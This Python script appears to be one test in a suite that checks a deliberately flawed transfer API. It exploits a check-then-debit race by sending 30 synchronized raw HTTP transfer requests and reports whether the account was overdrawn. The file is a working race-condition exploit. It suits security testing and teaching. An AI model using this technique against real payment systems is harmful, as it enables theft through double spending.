#!/usr/bin/env python3
"""FLAW: the balance check and the debit are not atomic and share no transaction, so
N concurrent transfers all pass the same check and overdraw the account N times."""
import json
import socket
import threading
import time
from collections import Counter
from urllib.parse import urlparse

from _common import BASE, banner, register, balance, transfer, verdict

banner("03 - TOCTOU race between the balance check and the debit",
       "SELECT balance -> if/raise -> UPDATE runs outside any transaction; no row lock, no re-check")

CONCURRENCY = 30
# A race is luck, so a few clean rounds prove nothing. On a slow machine it takes more of
# them, and there they are quick.
MIN_ROUNDS, MIN_SECONDS = 20, 10

source, src_h = register("attacker")
sink, sink_h = register("sink")
start = balance(source, src_h)
sink_start = balance(sink, sink_h)
print(f"\n  source account {source}: {start}")
print(f"  sink   account {sink}: {sink_start}")
print(f"\n  {CONCURRENCY} transfers of {start} at once from account {source}, again and again:")

u = urlparse(BASE)
host, port = u.hostname, u.port or 80
body = json.dumps({"source_id": source, "dest_id": sink, "amount": start}).encode()
request = (
    b"POST /transfers HTTP/1.1\r\n"
    b"Host: " + host.encode() + b":" + str(port).encode() + b"\r\n"
    b"Authorization: " + src_h["Authorization"].encode() + b"\r\n"
    b"Content-Type: application/json\r\n"
    b"Content-Length: " + str(len(body)).encode() + b"\r\n"
    b"Connection: close\r\n\r\n" + body
)


def fire_together():
    """Send every request at the same moment. Returns the status codes."""
    # Pre-connect every socket, then release all writes at once so the requests
    # land inside each other's check->update window.
    socks = []
    for _ in range(CONCURRENCY):
        s = socket.create_connection((host, port), timeout=60)
        s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        socks.append(s)

    codes = [None] * CONCURRENCY
    gate = threading.Barrier(CONCURRENCY)

    def fire(i):
        gate.wait()
        try:
            socks[i].sendall(request)
            chunk = socks[i].recv(64)
            codes[i] = chunk.split(b" ")[1].decode() if b" " in chunk else "?"
        except Exception as exc:
            codes[i] = type(exc).__name__
        finally:
            socks[i].close()

    threads = [threading.Thread(target=fire, args=(i,)) for i in range(CONCURRENCY)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    return Counter(codes)


REFUSALS = {"400", "409", "503"}
exploited, held, rounds, began = False, 0, 0, time.monotonic()
while rounds < MIN_ROUNDS or time.monotonic() - began < MIN_SECONDS:
    rounds += 1
    codes = fire_together()
    s1, k1 = balance(source, src_h), balance(sink, sink_h)
    print(f"  round {rounds}: {dict(codes)}; source {start} -> {s1}, sink {sink_start} -> {k1}")

    exploited = k1 - sink_start > start  # more arrived than the source ever held
    if exploited:
        break
    if (codes["200"] == 1 and set(codes) <= REFUSALS | {"200"}
            and (s1, k1) == (0, sink_start + start)):
        held += 1
    # Put the money back for the next round.
    transfer(sink, source, k1 - sink_start, sink_h)

verdict(
    exploited=exploited,
    blocked=held == rounds,
    how=f"{codes['200']} transfers of {start} accepted from an account that held {start}: "
        f"account {source} is at {s1}, and account {sink} gained {k1 - sink_start}",
    why=f"exactly 1 of {CONCURRENCY} got through, {rounds} rounds in a row",
)
